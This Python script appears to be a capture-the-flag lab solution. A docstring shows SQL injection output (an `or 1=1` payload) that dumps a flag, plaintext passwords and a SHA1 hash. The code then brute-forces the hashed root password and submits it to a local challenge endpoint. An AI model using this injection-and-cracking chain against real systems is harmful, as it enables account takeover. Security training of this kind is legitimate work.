#!/usr/bin/env python3
# -*- coding: utf-8 -*-

###################
#    This file implements the last bruteforce attack for the lab
#    Copyright (C) 2026  Maurice Lambert

#    This program is free software: you can redistribute it and/or modify
#    it under the terms of the GNU General Public License as published by
#    the Free Software Foundation, either version 3 of the License, or
#    (at your option) any later version.

#    This program is distributed in the hope that it will be useful,
#    but WITHOUT ANY WARRANTY; without even the implied warranty of
#    MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
#    GNU General Public License for more details.

#    You should have received a copy of the GNU General Public License
#    along with this program.  If not, see <https://www.gnu.org/licenses/>.
##################

from hashlib import sha1

"""
        <h2>Generated query</h2><pre>SELECT * FROM users WHERE username LIKE '%alicealice' or 1=1 ; --%';</pre><h2>Result</h2><pre>(1, '%', 'You got the flag, congratulations!', 'FLAG{sqlite_injection}')
(2, 'alice', 'Alice account', 'Alice123!')
(3, 'bob', 'Bob account', 'Bob987#')
(4, 'charlie', 'Charlie account', 'Charlie345@')
(5, 'root', 'Target credentials for /challenge5.3', '3cbbd8ab7cad6f899e2b6697af278f2c9efc8015')
</pre>
"""

username = 'root'
password = username.title()

for number in range(1000):
    found = True
    test = password + str(number).rjust(3, '0')
    for char in "&~#\"'{}()[]-|`^@$£%*!§/:;.?,":
        test_password = (test + char).encode()
        if sha1(test_password).hexdigest() == '3cbbd8ab7cad6f899e2b6697af278f2c9efc8015':
            print(test_password)
            break
    else:
        found = False
    if found:
        break

from urllib.request import urlopen, Request
from urllib.parse import quote
print(urlopen(Request("http://127.0.0.1:8080/challenge5.3", data=b'username=root&password=' + quote(test_password.decode()).encode())).read().decode())
